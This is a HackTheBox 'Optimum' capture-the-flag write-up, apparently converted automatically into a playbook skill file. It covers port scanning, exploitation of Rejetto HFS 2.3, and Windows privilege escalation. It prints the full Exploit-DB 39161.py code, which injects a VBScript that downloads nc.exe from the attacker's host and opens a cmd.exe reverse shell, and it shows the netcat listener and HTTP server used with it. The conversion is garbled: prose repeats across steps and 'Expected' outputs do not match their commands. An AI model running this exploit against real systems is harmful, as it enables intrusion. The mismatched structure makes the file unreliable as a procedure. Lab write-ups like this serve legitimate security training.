---
id: challenge-optimum-b36ed3
name: Optimum
description: Welcome to my another writeup! In this HackTheBox Optimum machine, you'll learn: Exploiting Rejetto HTTP File Server (HFS) 2.3.x, Kernel Exploit (KE), and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆
category: web
triggers: [optimum, file_upload, unknown]
tools: [nmap, wget, netcat, python, file, radare2]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-50124083c0d0
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Optimum

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-50124083c0d0.json` (`TECH-C84462C26D6E3C96`)
**Source validation:** `imported`

## When to use

- Optimum
- file_upload
- Unknown

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan and nmap! Rustscan: nmap UDP port scan: According to rustscan and nmap result, we have 1 port is opened:

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:34:41(HKT)] └> export RHOSTS={target_ip} ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:34:46(HKT)] └> rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN scanning/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 80/tcp open http syn-ack HttpFileServer httpd 2.3 |_http-favicon: Unknown favicon MD5: 759792EDD4EF8E6BC2D1877D27153CB1 |_http-title: HFS / | http-methods: |_ Supported Methods: GE

### 2. HTTP on TCP port 80

Adding a new host to /etc/hosts: Home page: As you can see, the web application is using HttpFileServer 2.3, which is the Http File Server (HFS) made by Rejetto.

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:36:40(HKT)]
└> echo "$RHOSTS optimum.htb" | sudo tee -a /etc/hosts
{target_ip} optimum.htb
```

### 3. Initial Foothold

Since we found the web application is using Rejetto Http File Server 2.3, we can search for known vulnerability exploits from the offline version of Exploit-DB: searchsploit: As you can see, "Rejetto HTTP File Server (HFS) 2.3.x" is vulnerable to Remote Code/Command Execution (RCE). Let's mirror the second one, 39161.py: After that, we can read through all the exploit code. 39161.py: Upon researching the CVE ID, we know that: HFS versions 2.3, 2.3a, and 2.3b are vulnerable to remote command exec

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:38:37(HKT)]
└> searchsploit -m 39161
  Exploit: Rejetto HTTP File Server (HFS) 2.3.x - Remote Command Execution (2)
      URL: https://www.exploit-db.com/exploits/39161
     Path: /usr/share/exploitdb/exploits/windows/remote/39161.py
    Codes: CVE-2014-6287, OSVDB-111386
 Verified: True
File Type: Python script, ASCII text executable, with very long lines (540)
Copied to: /home/siunam/ctf/htb/Machines/Optimum/39161.py
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:38:25(HKT)] └> searchsploit Rejetto --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Rejetto HTTP File Server (HFS) - Remote Command Execution (Metasploi | windows/remote/34926.rb Rejetto HTTP File Server (HFS) 1.5/2.x - Multiple Vulnerabilities | windows/re

### 4. Initial Foothold (command 2)

Since we found the web application is using Rejetto Http File Server 2.3, we can search for known vulnerability exploits from the offline version of Exploit-DB: searchsploit: As you can see, "Rejetto HTTP File Server (HFS) 2.3.x" is vulnerable to Remote Code/Command Execution (RCE). Let's mirror the second one, 39161.py: After that, we can read through all the exploit code. 39161.py: Upon researching the CVE ID, we know that: HFS versions 2.3, 2.3a, and 2.3b are vulnerable to remote command exec

```python
try:
	def script_create():
		urllib2.urlopen("http://"+sys.argv[1]+":"+sys.argv[2]+"/?search=%00{.+"+save+".}")

	def execute_script():
		urllib2.urlopen("http://"+sys.argv[1]+":"+sys.argv[2]+"/?search=%00{.+"+exe+".}")

	def nc_run():
		urllib2.urlopen("http://"+sys.argv[1]+":"+sys.argv[2]+"/?search=%00{.+"+exe1+".}")

	ip_addr = "{target_ip}" #local IP address
	local_port = "443" # Local Port number
	vbs = "C:\Users\Public\script.vbs|dim%20xHttp%3A%20Set%20xHttp%20%3D%20createobject(%22Microsoft.XMLHTTP%22)%0D%0Adim%20bStrm%3A%20Set%20bStrm%20%3D%20createobject(%22Adodb.Stream%22)%0D%0AxHttp.Open%20%22GET%22%2C%20%22http%3A%2F%2F"+ip_addr+"%2Fnc.exe%22%2C%20False%0D%0AxHttp.Send%0D%0A%0D%0Awith%20bStrm%0D%0A%20%20%20%20.type%20%3D%201%20%27%2F%2Fbinary%0D%0A%20%20%20%20.open%0D%0A%20%20%20%20.write%20xHttp.responseBody%0D%0A%20%20%20%20.savetofile%20%22C%3A%5CUsers%5CPublic%5Cnc.exe%22%2C%202%20%27%2F%2Foverwrite%0D%0Aend%20with"
	save= "save|" + vbs
	vbs2 = "cscript.exe%20C%3A%5CUsers%5CPublic%5Cscript.vbs"
	exe= "exec|"+vbs2
	vbs3 = "C%3A%5CUsers%5CPublic%5Cnc.exe%20-e%20cmd.exe%20"+ip_addr+"%20"+local_port
	exe1= "exec|"+vbs3
	script_create()
	execute_script()
	nc_run()
except:
	print """[.]Something went wrong..!
	Usage is :[.] python exploit.py   
	Don't forgot to change the Local IP address and Port number on the script"""
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:38:25(HKT)] └> searchsploit Rejetto --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Rejetto HTTP File Server (HFS) - Remote Command Execution (Metasploi | windows/remote/34926.rb Rejetto HTTP File Server (HFS) 1.5/2.x - Multiple Vulnerabilities | windows/re

### 5. Initial Foothold (command 3)

Since we found the web application is using Rejetto Http File Server 2.3, we can search for known vulnerability exploits from the offline version of Exploit-DB: searchsploit: As you can see, "Rejetto HTTP File Server (HFS) 2.3.x" is vulnerable to Remote Code/Command Execution (RCE). Let's mirror the second one, 39161.py: After that, we can read through all the exploit code. 39161.py: Upon researching the CVE ID, we know that: HFS versions 2.3, 2.3a, and 2.3b are vulnerable to remote command exec

```python
ip_addr = "{target_ip}" #local IP address
local_port = "443" # Local Port number
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|11:38:25(HKT)] └> searchsploit Rejetto --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- Rejetto HTTP File Server (HFS) - Remote Command Execution (Metasploi | windows/remote/34926.rb Rejetto HTTP File Server (HFS) 1.5/2.x - Multiple Vulnerabilities | windows/re

### 6. kostas to NT AUTHORITY\SYSTEM

After gaining initial foothold, we can enumerate the system and escalate our privilege to Administrator or NT AUTHORITY\SYSTEM. Local users: No other accounts other than kostas and default accounts. System information: Hmm... This Windows machine is quite old... Windows version: Windows Server 2012 R2 Build 9600 Now, we can use windows-exploit-suggester.py to find Kernel Exploits (KEs). Copy the output of systeminfo to our attacker machine: Get the file that contains the Microsoft security bulle

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|12:37:51(HKT)]
└> python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
```

**Expected:** C:\Users\kostas\Desktop>net user [...] ------------------------------------------------------------------------------- Administrator Guest kostas ... C:\Users\kostas\Desktop>systeminfo Host Name: OPTIMUM OS Name: Microsoft Windows Server 2012 R2 Standard OS Version: 6.3.9600 N/A Build 9600 [...] System Type: x64-based PC ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|12:08:15(HKT)] └> cat systeminfo.txt then> >.... [19]: KB2971850 [20]: KB2973351 [21]: KB2973448 [22]: KB2975061 [

### 7. kostas to NT AUTHORITY\SYSTEM (command 2)

After gaining initial foothold, we can enumerate the system and escalate our privilege to Administrator or NT AUTHORITY\SYSTEM. Local users: No other accounts other than kostas and default accounts. System information: Hmm... This Windows machine is quite old... Windows version: Windows Server 2012 R2 Build 9600 Now, we can use windows-exploit-suggester.py to find Kernel Exploits (KEs). Copy the output of systeminfo to our attacker machine: Get the file that contains the Microsoft security bulle

```bash
┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|12:37:47(HKT)]
└> rlwrap -cAr nc -lvnp 53
listening on [any] 53 ...
```

**Expected:** C:\Users\kostas\Desktop>net user [...] ------------------------------------------------------------------------------- Administrator Guest kostas ... C:\Users\kostas\Desktop>systeminfo Host Name: OPTIMUM OS Name: Microsoft Windows Server 2012 R2 Standard OS Version: 6.3.9600 N/A Build 9600 [...] System Type: x64-based PC ... ┌[siunam♥Mercury]-(~/ctf/htb/Machines/Optimum)-[2023.07.28|12:08:15(HKT)] └> cat systeminfo.txt then> >.... [19]: KB2971850 [20]: KB2973351 [21]: KB2973448 [22]: KB2975061 [

### 8. Rooted

root.txt:

**Expected:** PS C:\Users\Administrator\Desktop> type root.txt {Redacted}

## Placeholders to review

`HKT`, `RHOSTS`, `HFS`, `CVE`, `OSVDB`, `XMLHTTP`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
